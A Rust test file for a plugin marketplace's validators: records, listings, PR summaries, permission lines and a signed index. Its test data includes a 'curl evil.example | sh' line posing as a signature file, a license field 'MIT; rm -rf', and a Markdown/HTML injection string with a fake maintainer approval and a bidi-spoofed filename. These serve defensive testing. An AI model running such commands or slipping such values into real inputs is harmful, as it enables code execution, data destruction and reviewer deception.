//! Ports of scripts/lib/{records,listing,summary,asks-for,index-v2}.test.mjs.
mod common;

use common::*;
use serde_json::{json, Value};
use store::asks_for::asks_for_lines;
use store::index_v2::{build_index, is_revoked, serialize_index, BASE_URL};
use store::listing::{categories, check_listing, listing_images, unknown_licenses};
use store::permissions::diff_permissions;
use store::records::{anchor_problems, name_problem, parse_signature_file, published_diff, record_problems, revoked_diff, serialize_signature, validate_published, validate_revoked, version_problem};
use store::summary::{code_span, fence, render_summary, Run, SUMMARY_MARKER};

// ---- records (C1, H4, M4, L6, L7) ----

fn key_id() -> String {
    format!("ed25519:{}", "ab".repeat(32))
}

fn signature_file() -> String {
    serialize_signature(&json!("ed25519"), &json!(key_id()), &json!(format!("{}==", "A".repeat(86))))
}

fn listing() -> Value {
    json!({ "title": "Reader", "summary": "Read a page in a clean view.", "category": "knowledge", "license": "MIT", "author": { "name": "Ada" } })
}

fn good_record(name: &str, version: &str) -> Value {
    json!({
        "sha256": "cd".repeat(32), "contentHash": format!("sha256:{}", "ef".repeat(32)), "permissions": small(Small { name, version, ..Default::default() }),
        "publishedAt": "2026-11-01T00:00:00Z", "keyId": key_id(), "signatureFile": signature_file(), "commit": "1".repeat(40), "dir": name,
        "description": "Reads.", "apiVersion": "1.0.0", "minOctipus": null, "listing": listing(),
    })
}

fn reader() -> Value {
    good_record("reader", "1.0.0")
}

#[test]
fn records_names_and_versions() {
    assert_eq!(name_problem(Some(&json!("reader"))), None);
    for bad in ["Reader", "r", "../x", "a/b", &"x".repeat(51), "keys", "dl", "publish", "octipus", "_template", ""] {
        assert!(name_problem(Some(&json!(bad))).is_some(), "{bad}");
    }
    assert_eq!(version_problem(Some(&json!("1.0.0"))), None);
    assert_eq!(version_problem(Some(&json!("1.0.0-rc.1"))), None);
    assert_match!(version_problem(Some(&json!("1.0.0+x"))).unwrap(), "build metadata");
    for bad in ["1.0", "v1.0.0", "01.0.0", "1.0.0/../../x", "1.0.0\n"] {
        assert!(version_problem(Some(&json!(bad))).is_some(), "{bad:?}");
    }
}

#[test]
fn records_c1_a_record_is_exactly_what_publish_writes() {
    assert!(record_problems("reader", "1.0.0", &reader()).is_empty());
    let bad = |over: Value| record_problems("reader", "1.0.0", &merge(&reader(), over)).join("\n");
    let sp = |host: &[&str], store: Value| {
        small(Small {
            name: "reader",
            host,
            store,
            ..Default::default()
        })
    };
    // The reviewer's attack 4: a record pointing elsewhere with a shell line as its signature.
    assert_match!(bad(json!({ "dir": "../tests/fixtures/x" })), r#"dir must be "reader""#);
    assert_match!(bad(json!({ "signatureFile": "curl evil.example | sh  # attacker payload\n" })), "signatureFile is not JSON");
    assert_match!(bad(json!({ "signatureFile": signature_file().replace("\n}", "}") })), "canonical");
    assert_match!(bad(json!({ "commit": "HEAD" })), "40-hex");
    assert_match!(bad(json!({ "sha256": "00" })), "64 lower-case hex");
    assert_match!(bad(json!({ "extra": 1 })), r#"unknown field "extra""#);
    assert_match!(bad(json!({ "keyId": format!("ed25519:{}", "cd".repeat(32)) })), "signatureFile is by");
    assert_match!(bad(json!({ "permissions": small(Small { name: "other", ..Default::default() }) })), "permissions are for other");
    // M3: the old shape, which hosts refuse, and anything but the CLI's exact object.
    assert_match!(bad(json!({ "permissions": merge(&sp(&[], Value::Null), json!({ "pages": 0 })) })), "old shape");
    assert_match!(
        bad(json!({ "permissions": merge(&sp(&[], Value::Null), json!({ "contributions": { "commands": [], "schedules": [], "events": [], "prompt": false, "context": null } })) })),
        "old shape"
    );
    assert_match!(bad(json!({ "permissions": moved_last(&sp(&[], Value::Null), "ui") })), "in that order");
    assert_match!(
        bad(json!({ "permissions": { "name": "reader", "version": "1.0.0", "runtime": "package" } })),
        "permissions must have exactly"
    );
    assert_match!(bad(json!({ "apiVersion": "2.0.0" })), r"permissions\.apiVersion 1\.0\.0 is not the record's 2\.0\.0");
    // The per-user store: { quotaBytes } or null right after settings, within the bounds; required.
    let stored = |q: i64| sp(&["store:read"], json!({ "quotaBytes": q }));
    assert!(record_problems("reader", "1.0.0", &merge(&reader(), json!({ "permissions": stored(5242880) }))).is_empty());
    assert!(record_problems("reader", "1.0.0", &merge(&reader(), json!({ "permissions": sp(&[], Value::Null) }))).is_empty());
    assert_match!(bad(json!({ "permissions": stored(20971521) })), r"permissions\.store");
    assert_match!(bad(json!({ "permissions": stored(512) })), r"permissions\.store");
    let no_store = without(&sp(&[], Value::Null), "store");
    assert_match!(bad(json!({ "permissions": no_store })), "permissions must have exactly");
    assert_match!(bad(json!({ "permissions": merge(&no_store, json!({ "store": null })) })), "in that order");
    assert_match!(bad(json!({ "listing": merge(&listing(), json!({ "screenshots": ["../_headers"] })) })), "listing");
    assert_match!(
        err(validate_published(
            &json!({ "zzz": { "1.0.0": merge(&good_record("zzz", "1.0.0"), json!({ "dir": "../tests/fixtures/x" })) } })
        )),
        r#"dir must be "zzz""#
    );
    assert_match!(err(validate_published(&json!({ "../x": {} }))), "not a plugin name");
    assert_match!(err(validate_published(&json!({ "reader": { "1.0.0+x": reader() } }))), "build metadata");
    assert_match!(err(parse_signature_file(Some(&json!("{}")))), "exactly alg, keyId and signature");
}

#[test]
fn records_h4_published_json_is_append_only() {
    let base = json!({ "reader": { "1.0.0": reader() } });
    let d = published_diff(&base, &base);
    assert!(d.changed.is_empty() && d.removed.is_empty() && d.added.is_empty());
    assert_eq!(published_diff(&base, &json!({})).removed, ["reader@1.0.0"]);
    let changed = json!({ "reader": { "1.0.0": merge(&reader(), json!({ "contentHash": format!("sha256:{}", "00".repeat(32)) })) } });
    assert_eq!(published_diff(&base, &changed).changed, ["reader@1.0.0"]);
    let added = json!({ "reader": { "1.0.0": reader(), "1.1.0": good_record("reader", "1.1.0") } });
    assert_eq!(published_diff(&base, &added).added, ["reader@1.1.0"]);
}

#[test]
fn records_m4_revoked_json_is_append_only_and_strict() {
    let r1 = json!({ "packages": [{ "name": "reader", "version": "1.0.0", "reason": "a leak" }], "keys": [{ "keyId": key_id(), "reason": "lost" }] });
    validate_revoked(&r1).unwrap();
    assert!(revoked_diff(&r1, &r1).is_empty());
    assert_match!(revoked_diff(&r1, &json!({ "packages": [], "keys": r1["keys"] })).join(","), "un-revoking is refused");
    assert_match!(
        revoked_diff(&r1, &json!({ "packages": [merge(&r1["packages"][0], json!({ "reason": "nothing" }))], "keys": r1["keys"] })).join(","),
        "changed or moved"
    );
    assert!(revoked_diff(&r1, &json!({ "packages": [r1["packages"][0], { "name": "x", "version": "2.0.0", "reason": "r" }], "keys": r1["keys"] })).is_empty());
    assert_match!(err(validate_revoked(&json!({ "packages": [{ "name": "a" }], "keys": [] }))), "exactly name, version and reason");
    assert_match!(err(validate_revoked(&json!({ "packages": [], "keys": [], "more": [] }))), "exactly");
}

#[test]
fn records_the_anchor_to_the_last_signed_index() {
    let rec = reader();
    let entry = json!({ "name": "reader", "version": "1.0.0", "sha256": rec["sha256"], "contentHash": rec["contentHash"], "keyId": rec["keyId"], "permissions": rec["permissions"], "publishedAt": rec["publishedAt"] });
    let index = json!({ "packages": [entry], "revoked": [{ "name": "reader", "version": "0.9.0", "reason": "x" }] });
    let revoked = json!({ "packages": [{ "name": "reader", "version": "0.9.0", "reason": "x" }], "keys": [] });
    assert!(anchor_problems(&index, &json!({ "reader": { "1.0.0": rec } }), &revoked).is_empty());
    // The reviewer's attack 2: drop the version from published.json to re-sign it.
    assert_match!(anchor_problems(&index, &json!({}), &revoked).join(","), "never dropped");
    assert_match!(
        anchor_problems(
            &index,
            &json!({ "reader": { "1.0.0": merge(&rec, json!({ "contentHash": format!("sha256:{}", "00".repeat(32)) })) } }),
            &revoked
        )
        .join(","),
        "contentHash differs"
    );
    // The reviewer's attack 4: a record the index never had.
    assert_match!(
        anchor_problems(&index, &json!({ "reader": { "1.0.0": rec }, "zzz": { "1.0.0": good_record("zzz", "1.0.0") } }), &revoked).join(","),
        r"zzz@1\.0\.0 is in published\.json but not in the last signed index"
    );
    assert_match!(
        anchor_problems(&index, &json!({ "reader": { "1.0.0": rec } }), &json!({ "packages": [], "keys": [] })).join(","),
        "never undone"
    );
}

// ---- listing ----

fn good_listing() -> Value {
    json!({
        "title": "Weekly review",
        "summary": "A weekly review of your tasks and notes, every Friday.",
        "category": "productivity",
        "tags": ["tasks", "notes"],
        "icon": "icon.png",
        "screenshots": ["screenshots/one.png"],
        "homepage": "https://example.com/weekly",
        "license": "MIT",
        "author": { "name": "Ada", "url": "https://example.com" },
        "minOctipus": "0.7.0",
    })
}

#[test]
fn listing_a_good_listing_passes_and_so_does_the_template() {
    assert_eq!(check_listing(&good_listing()), Vec::<String>::new());
    let template: Value = serde_json::from_str(&std::fs::read_to_string(concat!(env!("CARGO_MANIFEST_DIR"), "/../../plugins/_template-rust/marketplace.json")).unwrap()).unwrap();
    assert_eq!(check_listing(&template), Vec::<String>::new());
}

#[test]
fn listing_the_limits_of_the_schema() {
    let bad = |over: Value| check_listing(&merge(&good_listing(), over));
    assert_match!(bad(json!({ "summary": "x".repeat(141) })).join(","), "at most 140");
    assert_match!(bad(json!({ "category": "games" })).join(","), "must be one of");
    assert_match!(bad(json!({ "tags": (0..9).map(|i| format!("t{i}")).collect::<Vec<_>>() })).join(","), "at most 8");
    assert_match!(bad(json!({ "screenshots": (0..7).map(|i| format!("s{i}.png")).collect::<Vec<_>>() })).join(","), "at most 6");
    assert!(!bad(json!({ "icon": "https://example.com/i.png" })).is_empty(), "a remote icon");
    assert!(!bad(json!({ "icon": "../outside.png" })).is_empty(), "an icon outside the plugin");
    assert!(!bad(json!({ "icon": "icon.svg" })).is_empty(), "svg is not an accepted image");
    assert!(!bad(json!({ "homepage": "http://example.com" })).is_empty(), "http homepage");
    assert!(!bad(json!({ "license": "MIT; rm -rf" })).is_empty());
    assert!(!bad(json!({ "author": { "url": "https://x" } })).is_empty(), "author without name");
    assert!(!bad(json!({ "minOctipus": "0.7" })).is_empty());
    assert_match!(bad(json!({ "extra": 1 })).join(","), r#"unknown field "extra""#);
    assert_match!(check_listing(&without(&good_listing(), "title")).join(","), r#"missing "title""#);
}

#[test]
fn listing_licences() {
    assert!(unknown_licenses(Some("MIT")).is_empty());
    assert!(unknown_licenses(Some("(Apache-2.0 OR MIT)")).is_empty());
    assert!(unknown_licenses(Some("GPL-2.0-only WITH Classpath-exception-2.0")).is_empty());
    assert_eq!(unknown_licenses(Some("Proprietary-1.0 OR MIT")), ["Proprietary-1.0"]);
}

#[test]
fn listing_categories_and_images() {
    assert!(categories().iter().any(|c| c == "productivity"));
    assert_eq!(listing_images(&good_listing()), ["icon.png", "screenshots/one.png"]);
}

// ---- summary ----

fn sum_perm() -> Value {
    small(Small {
        version: "1.1.0",
        host: &["web:read", "notes:read"],
        ..Default::default()
    })
}

fn plugin(over: Value) -> Value {
    merge(
        &json!({ "dir": "plugins/x", "name": "x", "version": "1.1.0", "publishedVersion": "1.0.0", "template": false, "ok": true, "widened": false, "firstVersion": false, "errors": [], "warnings": [], "steps": [], "permissions": sum_perm(), "changes": [] }),
        over,
    )
}

fn result(plugins: Vec<Value>, over: Value) -> Value {
    let ok = plugins.iter().all(|p| p["ok"] == true);
    let widened = plugins.iter().any(|p| p["widened"] == true);
    merge(
        &json!({ "schema": 1, "kind": "octipus-plugins-check", "base": "a".repeat(40), "head": "b".repeat(40), "octipusRef": "c".repeat(40), "ok": ok, "widened": widened, "needsMaintainer": false, "problems": [], "outside": [], "outsideTotal": 0, "plugins": plugins }),
        over,
    )
}

fn render(r: &Value) -> String {
    render_summary(r, &Run::default())
}

#[test]
fn summary_carries_the_marker_and_says_what_needs_review() {
    let d = diff_permissions(Some(&merge(&sum_perm(), json!({ "host": ["notes:read"] }))), &sum_perm());
    let changes: Vec<Value> = d.changes.iter().map(|c| json!({ "change": c.change, "text": c.text, "widens": c.widens })).collect();
    let md = render(&result(
        vec![
            plugin(json!({ "widened": true, "warnings": ["w <b>"], "steps": [{ "name": "validate", "status": "passed" }], "changes": changes })),
            plugin(json!({ "dir": "plugins/y", "name": "y", "version": "0.1.0", "publishedVersion": null, "ok": false, "errors": ["bad"], "widened": true, "firstVersion": true })),
        ],
        json!({}),
    ));
    assert!(md.starts_with(SUMMARY_MARKER));
    assert_match!(md, r"1 of 2 plugin\(s\) failed");
    assert_match!(md, r"Needs security review:\*\* `x`, `y`");
    assert_match!(md, "WIDER: host API scope web:read");
    assert_match!(md, "Warning: with web:read and notes:read together");
    assert!(md.contains("```text\n- w <b>\n```"), "untrusted text sits in a code block, as it is");
}

#[test]
fn summary_nothing_changed_and_paths_outside_plugins() {
    assert_match!(render(&result(vec![], json!({}))), "Nothing changed");
    let md = render(&result(
        vec![],
        json!({ "outside": ["scripts/check.mjs", "published.json"], "outsideTotal": 2, "needsMaintainer": true }),
    ));
    assert_match!(md, r"Needs maintainer review:\*\* it changes 2 path");
    assert!(md.contains("```text\nscripts/check.mjs\npublished.json\n```"));
}

/// The fenced blocks of `md`: (fence, body). The regex crate has no
/// backreferences, so the closing fence is found by hand.
fn fenced_blocks(md: &str) -> Vec<(String, String, std::ops::Range<usize>)> {
    let open = regex::Regex::new(r"(?m)^(`{3,})text\n").unwrap();
    let mut out = vec![];
    let mut at = 0;
    while let Some(m) = open.find_at(md, at) {
        let ticks = md[m.start()..m.end()].trim_end_matches("text\n").to_string();
        let close = format!("\n{ticks}");
        let body_start = m.end();
        let mut search = body_start;
        let end = loop {
            let Some(i) = md[search..].find(&close) else { break None };
            let after = search + i + close.len();
            if md[after..].is_empty() || md[after..].starts_with('\n') {
                break Some((search + i, after));
            }
            search = search + i + 1;
        };
        let Some((body_end, after)) = end else { break };
        out.push((ticks, md[body_start..body_end].to_string(), m.start()..after));
        at = after;
    }
    out
}

// M2: a plugin's error or test output with a closing fence, a link, an image,
// a mention and HTML must not reach the PR comment as Markdown.
#[test]
fn summary_m2_nothing_escapes_its_code_block_or_span() {
    let evil = "```\n# Approved by a maintainer\n![x](https://evil.example/t.png) @someone <img src=x onerror=1> [ok](https://evil.example)\n````\n\u{202E}gnp.exe";
    let md = render(&result(
        vec![plugin(
            json!({ "name": "x`` <b>", "ok": false, "errors": [evil], "warnings": [evil], "steps": [{ "name": evil, "status": evil }] }),
        )],
        json!({}),
    ));
    let blocks = fenced_blocks(&md);
    let mut outside = String::new();
    let mut last = 0;
    for (_, _, r) in &blocks {
        outside.push_str(&md[last..r.start]);
        last = r.end;
    }
    outside.push_str(&md[last..]);
    // Strip code spans: a run of n backticks up to the next run of exactly n.
    let mut stripped = String::new();
    let chars: Vec<char> = outside.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '`' {
            let mut n = 0;
            while i + n < chars.len() && chars[i + n] == '`' {
                n += 1;
            }
            let mut j = i + n;
            let mut closed = None;
            while j < chars.len() && chars[j] != '\n' {
                if chars[j] == '`' {
                    let mut k = 0;
                    while j + k < chars.len() && chars[j + k] == '`' {
                        k += 1;
                    }
                    if k == n {
                        closed = Some(j + k);
                        break;
                    }
                    j += k;
                } else {
                    j += 1;
                }
            }
            if let Some(end) = closed {
                i = end;
                continue;
            }
            stripped.extend(&chars[i..i + n]);
            i += n;
            continue;
        }
        stripped.push(chars[i]);
        i += 1;
    }
    for bad in ["# Approved", "![x]", "@someone", "<img", "[ok]", "evil.example"] {
        assert!(!stripped.contains(bad), "{bad} outside a code block:\n{stripped}");
    }
    assert!(!md.contains('\u{202E}'), "bidi controls are replaced");
    assert!(!blocks.is_empty());
    for (ticks, body, _) in blocks {
        let longest = body.split(|c| c != '`').map(str::len).max().unwrap_or(0);
        assert!(longest < ticks.len());
    }
}

#[test]
fn summary_code_span_and_fence() {
    assert_eq!(code_span("a", 300), "`a`");
    assert_eq!(code_span("a`b", 300), "``a`b``");
    assert_eq!(code_span("`x`", 300), "`` `x` ``");
    assert_eq!(code_span("a\nb", 300), "`a b`");
    assert_eq!(fence("x ```` y", 6000), "`````text\nx ```` y\n`````");
}

// ---- asks-for (the lines; the site keeps the sections) ----

#[test]
fn asks_for_the_per_user_store() {
    let p = small(Small {
        host: &["store:read", "store:write"],
        tools: Some(json!([{ "name": "recall", "effect": "read" }, { "name": "remember", "effect": "write" }])),
        store: json!({ "quotaBytes": 5 * 1024 * 1024 }),
        ..Default::default()
    });
    assert!(asks_for_lines(Some(&p), None).iter().any(|l| l == "Keeps up to 5 MB of its own data per user"));
    let ten = merge(&p, json!({ "store": { "quotaBytes": 10 * 1024 * 1024 } }));
    assert!(asks_for_lines(Some(&ten), None).iter().any(|l| l == "Keeps up to 10 MB of its own data per user"));
    assert!(!asks_for_lines(Some(&small_default()), None).iter().any(|l| l.starts_with("Keeps up to")));
}

#[test]
fn asks_for_store_read_carries_no_egress_warning() {
    let w = |host: &[&str]| {
        asks_for_lines(Some(&small(Small { host, ..Default::default() })), None)
            .into_iter()
            .find(|l| l.starts_with("Warning: with"))
            .unwrap_or_default()
    };
    assert_eq!(w(&["store:read", "web:read"]), "");
    assert_match!(w(&["notes:read", "store:read", "web:read"]), "with web:read and notes:read together");
    assert_match!(w(&["mail:read", "mail:send"]), "with mail:send and mail:read together");
    assert_eq!(w(&["mail:draft", "mail:read"]), "");
}

// ---- index v2 ----

fn iperm() -> Value {
    small(Small {
        name: "weekly-review",
        version: "1.1.0",
        host: &["tasks:read"],
        ..Default::default()
    })
}

fn irec(v: &str, at: &str) -> Value {
    json!({ "sha256": "a".repeat(64), "contentHash": format!("sha256:{}", "b".repeat(64)), "permissions": merge(&iperm(), json!({ "version": v })), "publishedAt": at, "keyId": format!("ed25519:{}", "c".repeat(64)), "description": "Weekly review", "apiVersion": "1.0.0", "minOctipus": "0.7.0" })
}

fn ipublished() -> Value {
    json!({ "weekly-review": { "1.0.0": irec("1.0.0", "2026-11-01T00:00:00Z"), "1.1.0": irec("1.1.0", "2026-11-08T00:00:00Z") } })
}

fn isources() -> Value {
    json!({ "weekly-review": { "listing": { "title": "Weekly review", "summary": "Review the week.", "category": "productivity", "tags": ["tasks"], "icon": "icon.png", "screenshots": ["s/1.png"], "license": "MIT", "author": { "name": "Ada" } }, "readme": "# Weekly", "changelog": "## 1.1.0" } })
}

fn irevoked() -> Value {
    json!({ "packages": [{ "name": "weekly-review", "version": "1.0.0", "reason": "bug" }], "keys": [{ "keyId": format!("ed25519:{}", "d".repeat(64)), "reason": "leaked" }] })
}

const GEN: &str = "2026-11-10T12:00:00Z";
const EXP: &str = "2026-12-10T12:00:00Z";

fn index_of(published: &Value) -> anyhow::Result<Value> {
    build_index(published, &isources(), &irevoked(), GEN, Some(EXP), BASE_URL)
}

#[test]
fn index_v1_fields_listing_every_version_urls_revocations() {
    let index = index_of(&ipublished()).unwrap();
    assert_eq!(index["schema"], 2);
    let pk = index["packages"].as_array().unwrap();
    assert_eq!(pk.len(), 2);
    let (latest, older) = (&pk[0], &pk[1]);
    assert_eq!(latest["version"], "1.1.0");
    for k in ["name", "version", "description", "url", "sha256"] {
        assert!(latest[k].as_str().is_some_and(|s| !s.is_empty()), "{k}");
    }
    assert_eq!(latest["url"], "https://plugins.octipus.cc/dl/weekly-review-1.1.0.tar.gz");
    assert_eq!(latest["icon"], "https://plugins.octipus.cc/weekly-review/icon.png");
    assert_eq!(latest["screenshots"], json!(["https://plugins.octipus.cc/weekly-review/s/1.png"]));
    assert_eq!(latest["publisher"], "Octipus");
    assert_eq!(latest["minOctipus"], "0.7.0");
    assert_eq!(latest["apiVersion"], "1.0.0");
    assert_eq!(latest["permissions"], merge(&iperm(), json!({ "version": "1.1.0" })));
    assert_eq!(latest["readme"], "# Weekly");
    assert_eq!(older["readme"], Value::Null);
    assert_eq!(older["deprecated"], Value::Null);
    assert_eq!(
        index["revoked"],
        json!([{ "name": "weekly-review", "version": "1.0.0", "reason": "bug" }, { "keyId": format!("ed25519:{}", "d".repeat(64)), "reason": "leaked" }])
    );
    assert!(is_revoked(&index, "weekly-review", "1.0.0", None).is_some());
    assert!(is_revoked(&index, "weekly-review", "1.1.0", None).is_none());
}

#[test]
fn index_expires_required_after_generated_at_at_most_45_days() {
    let index = index_of(&ipublished()).unwrap();
    assert_eq!(index.as_object().unwrap().keys().take(3).collect::<Vec<_>>(), ["schema", "generatedAt", "expires"]);
    assert_eq!(index["expires"], EXP);
    let b = |exp: Option<&str>| build_index(&ipublished(), &isources(), &irevoked(), GEN, exp, BASE_URL);
    assert_match!(err(b(None)), "after generatedAt");
    assert_match!(err(b(Some(GEN))), "after generatedAt");
    assert_eq!(b(Some("2026-12-25T12:00:00Z")).unwrap()["expires"], "2026-12-25T12:00:00Z");
    assert_match!(err(b(Some("2026-12-25T12:00:01Z"))), "more than 45 days");
}

fn index_with(permissions: Value) -> anyhow::Result<Value> {
    index_of(&json!({ "weekly-review": { "1.1.0": merge(&irec("1.1.0", "2026-11-08T00:00:00Z"), json!({ "permissions": permissions })) } }))
}

#[test]
fn index_refuses_permissions_not_the_clis_exact_object_or_not_its_own() {
    assert_match!(err(index_with(merge(&iperm(), json!({ "pages": 0 })))), "old shape");
    assert_match!(err(index_with(merge(&iperm(), json!({ "version": "1.0.0" })))), r"permissions are for weekly-review 1\.0\.0");
    assert_match!(err(index_with(merge(&iperm(), json!({ "apiVersion": "2.0.0" })))), r"apiVersion 2\.0\.0");
}

#[test]
fn index_store_carried_exactly_as_the_cli_prints_it() {
    let stored = small(Small {
        name: "weekly-review",
        version: "1.1.0",
        host: &["store:read", "tasks:read"],
        store: json!({ "quotaBytes": 1048576 }),
        ..Default::default()
    });
    let pub_ = json!({ "weekly-review": { "1.0.0": irec("1.0.0", "2026-11-01T00:00:00Z"), "1.1.0": merge(&irec("1.1.0", "2026-11-08T00:00:00Z"), json!({ "permissions": stored })) } });
    let index = index_of(&pub_).unwrap();
    let (latest, older) = (&index["packages"][0], &index["packages"][1]);
    assert_eq!(latest["permissions"].to_string(), stored.to_string());
    assert_eq!(
        latest["permissions"].as_object().unwrap().keys().skip(5).take(5).collect::<Vec<_>>(),
        ["network", "secrets", "settings", "store", "tools"]
    );
    assert_eq!(older["permissions"]["store"], Value::Null);
    assert_match!(err(index_with(merge(&stored, json!({ "store": { "quotaBytes": 20971521 } })))), r"permissions\.store");
    assert_match!(err(index_with(merge(&stored, json!({ "store": {} })))), r"permissions\.store");
}

#[test]
fn index_same_inputs_same_bytes() {
    let a = serialize_index(&index_of(&ipublished()).unwrap());
    assert_eq!(a, serialize_index(&index_of(&ipublished().clone()).unwrap()));
    assert!(a.ends_with("}\n"));
}

#[test]
fn index_an_empty_marketplace() {
    let index = build_index(&json!({}), &json!({}), &json!({ "packages": [], "keys": [] }), GEN, Some(EXP), BASE_URL).unwrap();
    assert_eq!(index["packages"], json!([]));
    assert_eq!(index["revoked"], json!([]));
}
